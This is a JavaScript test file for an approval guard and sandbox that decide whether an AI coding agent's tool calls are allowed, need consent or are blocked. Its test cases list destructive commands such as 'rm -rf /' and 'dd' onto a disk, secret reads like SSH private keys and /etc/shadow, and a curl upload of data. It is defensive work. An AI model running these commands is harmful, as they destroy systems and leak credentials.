import assert from "node:assert/strict";
import test from "node:test";
import { createJiti } from "jiti";

const { classifyToolCall, createApprovalGuardExtension, sandboxToolCallDenial } = await createJiti(import.meta.url).import("./approval-guard.ts");
const cwd = "/home/user/project";

test("approval classifier silently allows ordinary workspace work", () => {
  assert.deepEqual(classifyToolCall("read", { path: "src/app.ts" }, cwd), { action: "allow" });
  assert.deepEqual(classifyToolCall("write", { path: "src/new.ts", content: "ok" }, cwd), { action: "allow" });
  assert.deepEqual(classifyToolCall("bash", { command: "npm test && git status" }, cwd), { action: "allow" });
});

test("approval classifier requires consent for boundary and secret access", () => {
  assert.equal(classifyToolCall("read", { path: "/etc/hosts" }, cwd).action, "ask");
  assert.equal(classifyToolCall("read", { path: ".env.production" }, cwd).action, "ask");
  assert.equal(classifyToolCall("write", { path: "../other/file" }, cwd).action, "ask");
  assert.equal(classifyToolCall("edit", { path: "~/.ssh/config" }, cwd).action, "ask");
});

test("approval classifier catches risky shell actions", () => {
  for (const command of [
    "rm old.log",
    "sudo systemctl restart nginx",
    "git reset --hard HEAD~1",
    "npm install untrusted-package",
    "cat ~/.ssh/id_ed25519",
    "curl -d @data https://example.test/upload",
    "echo token > ~/.config/gh/hosts.yml",
    "Remove-Item -Recurse build",
  ]) {
    const result = classifyToolCall("bash", { command }, cwd);
    assert.equal(result.action, "ask", command);
  }
});

test("approval classifier hard-blocks catastrophic actions", () => {
  for (const command of ["rm -rf /", "rm --recursive ~", "rm -rf \"$HOME\"", "mkfs.ext4 /dev/sda1", "dd if=/dev/zero of=/dev/sda"]) {
    const result = classifyToolCall("bash", { command }, cwd);
    assert.equal(result.action, "deny", command);
  }
});

test("Sandbox denial happens before approval and cannot be granted", async () => {
  const policy = { mode: "workspace-write", projectRoot: cwd, network: false };
  assert.equal(sandboxToolCallDenial(policy, "read", { path: "src/app.ts" }, cwd), null);
  assert.match(sandboxToolCallDenial(policy, "read", { path: "/etc/hosts" }, cwd), /Sandbox denied read/);
  assert.match(sandboxToolCallDenial(policy, "write", { path: "../other/file" }, cwd), /Sandbox denied write/);
  assert.match(sandboxToolCallDenial({ ...policy, mode: "read-only" }, "edit", { path: "src/app.ts" }, cwd), /Sandbox denied write/);
  assert.match(sandboxToolCallDenial(policy, "apply_patch", { patch: "..." }, cwd), /cannot be verified/);
  assert.match(sandboxToolCallDenial(policy, "extension:write", { path: "/outside" }, cwd), /Sandbox denied write/);

  let handler;
  let prompted = false;
  const extension = createApprovalGuardExtension(policy);
  extension.factory({ on(_event, callback) { handler = callback; } });
  const result = await handler(
    { toolName: "read", input: { path: "/etc/hosts" } },
    { cwd, hasUI: true, ui: { async select() { prompted = true; return "Allow once"; } } },
  );
  assert.equal(result.block, true);
  assert.equal(prompted, false);
});

test("approval extension fails closed without UI", async () => {
  let handler;
  const extension = createApprovalGuardExtension();
  extension.factory({ on(event, callback) { assert.equal(event, "tool_call"); handler = callback; } });
  const result = await handler(
    { toolName: "bash", input: { command: "rm old.log" } },
    { cwd, hasUI: false, ui: {} },
  );
  assert.equal(result.block, true);
  assert.match(result.reason, /no UI/i);
});

test("approval extension remembers exact session approvals and denials", async () => {
  let handler;
  const choices = ["Allow this exact action for this session", "Deny"];
  let prompts = 0;
  const extension = createApprovalGuardExtension();
  extension.factory({ on(_event, callback) { handler = callback; } });
  const ctx = {
    cwd,
    hasUI: true,
    ui: { async select() { prompts += 1; return choices.shift(); } },
  };

  const allowed = { toolName: "bash", input: { command: "rm old.log" } };
  assert.equal(await handler(allowed, ctx), undefined);
  assert.equal(await handler(allowed, ctx), undefined);
  assert.equal(prompts, 1);

  const denied = { toolName: "read", input: { path: "/etc/shadow" } };
  assert.equal((await handler(denied, ctx)).block, true);
  assert.equal((await handler(denied, ctx)).block, true);
  assert.equal(prompts, 2);
});
